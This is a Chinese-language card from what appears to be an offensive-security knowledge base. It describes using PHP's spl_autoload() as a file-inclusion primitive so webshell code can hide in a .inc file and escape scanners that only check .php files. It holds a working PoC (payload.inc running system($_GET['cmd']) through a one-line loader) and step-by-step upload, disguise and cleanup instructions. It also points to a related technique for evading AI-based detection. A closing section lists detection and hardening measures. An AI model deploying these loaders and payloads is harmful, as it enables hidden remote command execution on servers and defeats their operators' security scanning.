---
id: web-php-rce-spl-autoload-direct-include-inc-webshell
title: spl_autoload 直接调用即 include：类名映射同名 .inc/.php 文件，payload 藏在非 .php 扩展里做免杀加载
type: scenario
domain: web
path: web/php/rce
technique: spl-autoload-direct-call-inc-extension-payload-include
tags:
- php
- webshell
- evasion
- av-bypass
- spl
- autoload
- file-inclusion
- inc-extension
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1048
  verified_at: '2026-12-10T16:48:18+08:00'
  notes: 已对照原文全文与全部6张图片核对：01为执行回显（非常规字符），02/03/05为1.php(131B)多引擎0/26安全判定，04为DOMDocument解析输出Title/Author，06为1.php(759B)0/26；图片仅佐证.php入口文件检出结果，载荷.inc/.xml未被扫描展示，卡内未夸大扫描结论。spl_autoload直接调用触发include的机制与PHP官方语义一致（默认spl_autoload_extensions=.inc,.php、include_path默认含.、包含文件不要求定义类），worker另以PHP7.3 CLI最小用例验证。parse_ini_file+Reflection与tempnam+include两个载体已被既有卡web-php-rce-webshell-business-data-carrier-obfuscation及write-then-include类卡覆盖，XML载体与该既有卡的DOMDocument+XPath段完全一致，跳过成立。卡片无来源/作者/URL泄漏，原文无受影响版本声明未填affected_versions。
url: /docs/web/php/rce/web-php-rce-spl-autoload-direct-include-inc-webshell/
draft: false
kb_aliases:
- spl_autoload 当文件包含用
- 自动加载器加载 .inc 马
- 类名映射文件包含
- 非 .php 扩展 webshell
- include_path 自动包含
---

## 一句话结论

PHP 内置的默认类自动加载函数 `spl_autoload($class)` 可以直接调用，它会按类名到 `include_path` 目录里查找 `<类名>.inc`、`<类名>.php` 并 `include_once`；被包含文件不要求真的定义同名类，任何代码都会执行。于是把恶意代码放进 `.inc`（或其它非 `.php` 扩展）文件、用一个只含 `spl_autoload("名字")` 的干净 `.php` 文件触发，即可让载荷文件躲开只扫 `.php` 的静态检测，而运行时照样执行。

## 原理

- **直接调用不是"注册"**：`spl_autoload()` 是 SPL 提供的默认加载实现（注册进自动加载栈的是 `spl_autoload_call`）。直接调用 `spl_autoload("x")` 会立即尝试加载类 `x` 对应的文件，而不是登记回调。
- **文件名映射规则**：把类名（在大小写敏感语义下按原样/小写处理）与 `spl_autoload_extensions`（默认 `.inc,.php`）依次拼接，在 `include_path`（默认通常含 `.`）中找到第一个存在的文件后 `include_once`。
- **不校验类定义**：include 过程只是执行文件；即使文件里没有任何 class 声明，`spl_autoload` 也不会报错阻止执行。因此它可以被当作"按文件名包含"的原语使用。
- **免杀要点**：恶意逻辑放在 `.inc` 等非 `.php` 扩展文件；扫描器/上传白名单通常只针对 `.php` 文件做内容检测，`.inc` 往往被视为配置/模板。入口 `.php` 只有一行看似业务化的 `spl_autoload(...)`（可配合 `class_exists()` 伪装成正常自动加载），不含 `system`/`eval`/`$_GET` 等敏感特征。
- **执行与 Web 映射无关**：代码执行发生在 include 时，恶意文件本身不需要被 Web 服务器当作 PHP 解析（甚至不需要能被 HTTP 直接访问），只要其路径在 include_path 中且 PHP 进程可读。
- **已本地验证（PHP 7.3 CLI）**：`1.inc` 写入 `<?php echo "INC_INCLUDED\n"; $GLOBALS["hit"]=1; ?>`，`t.php` 仅写 `spl_autoload("1");`，执行输出 `INC_INCLUDED` 且全局变量被置位，证明直接调用触发了 include；文件中未定义类 `1` 也不影响。

## 触发条件

- 目标 PHP 启用 SPL（默认内置），`spl_autoload_extensions` 包含目标扩展（默认 `.inc,.php`）。
- 攻击者能把 loader `.php` 与 payload 文件写到同一可包含目录（或在 `include_path` 内的任意目录），典型路径为上传/文件写入/模板写入。
- `include_path` 包含 payload 所在目录（默认含当前工作目录，Web 场景多为站点根或脚本目录）。
- `disable_functions` 未禁用 `spl_autoload`（默认未禁用）；检测体系只扫 `.php` 或按函数黑名单匹配。

## 利用步骤

1. 上传/写入载荷文件 `payload.inc`（或 `名字.inc`），内容为任意 PHP 代码，如 `<?php system($_GET['cmd']); ?>`；也可写成风格伪装的类方法。
2. 上传/写入 loader `payload.php`，内容仅 `<?php spl_autoload('payload'); ?>`；如需更像业务代码，可加 `if (!class_exists('Payload')) { spl_autoload('payload'); }`。
3. 访问 `payload.php`，确认 `payload.inc` 被执行（如回显命令结果）。
4. 若默认扩展/路径不匹配，可在 loader 内用 `ini_set('spl_autoload_extensions', '.inc')`/`set_include_path()` 调整，或以 `spl_autoload('payload', '.inc')` 显式指定（版本支持时）。
5. 清理/隐藏 loader 或使用随机文件名；载荷文件保持非 `.php` 扩展以避开针对 PHP 的扫描。

## PoC

```php
// payload.inc —— 隐藏的载荷（非 .php 扩展）
<?php system($_GET['cmd']); ?>
```

```php
// loader.php —— 表面只做“自动加载”
<?php
spl_autoload('payload');   // 查找 payload.inc / payload.php 并 include_once
```

```text
请求 /loader.php?cmd=whoami
预期：执行 payload.inc 中的 system，返回命令输出；
loader.php 本身不含 system/eval/$_GET 等敏感串，按 .php 单文件扫描难以命中。
```

```php
// 本地语言语义验证（PHP 7.3 CLI，示意）
// 1.inc: <?php echo "INC_INCLUDED\n"; $GLOBALS["hit"]=1; ?>
// t.php: <?php spl_autoload("1"); var_dump(isset($GLOBALS["hit"]));
// 输出 INC_INCLUDED + bool(true)，且 1.inc 未定义任何类
```

## 变体与关联

- 变体：`spl_autoload('名字', '.inc')` 或 `ini_set('spl_autoload_extensions', '.inc')` 显式指定扩展；`set_include_path()` 指向载荷目录。
- 变体：注册自定义 `spl_autoload_register` 回调按请求参数拼路径，则可从"固定名加载"升级为可控 LFI；Composer 等框架自动加载器的类名→文件映射同样可被当作包含原语。
- 变体：载荷放 `.phtml`/`.tpl`/无扩展文件，只要在 `include_path` 中并能被进程读取即可；扩展与 Web 解析映射无关。
- 关联：[[web-php-rce-webshell-business-data-carrier-obfuscation]]（载荷拆分/外置到业务数据载体绕 AI 检测的同类免杀思路）、[[web-php-deserialization-phar-wakeup-pregmatch-tostring-call-include-filter]]（另一类"合法 API 变文件包含/执行"的链）、文件包含类卡（include_path/LFI）。
- 边界：`include_path` 不含载荷目录、`spl_autoload_extensions` 被改为仅 `.php`、`spl_autoload` 被 `disable_functions` 禁用、或检测方对 `.inc` 也做内容扫描/行为监控时失效。

## 检测与防御

- 检测：源码/流量中出现 `spl_autoload(` 且参数非类定义可控、紧邻出现 `class_exists` 伪装；站点目录存在与 loader 同名的 `.inc`/`.phtml` 文件；`.inc` 文件包含 `<?php` 或危险调用；请求访问的 `.php` 只做加载却产生命令执行副作用。
- 修复：在入口层按白名单限制 `spl_autoload` 的类名与扩展；`ini_set('spl_autoload_extensions', '.php')` 并移除 `.inc`；确保 `include_path` 不含用户可写目录。
- 加固：把 `.inc`/`.phtml` 等扩展纳入上传与静态扫描范围；对用户可写目录禁止 include（`open_basedir` 不阻止程序自身 include，需配合目录权限）；RASP 在 include/文件执行点做行为监控而不是仅匹配函数名。
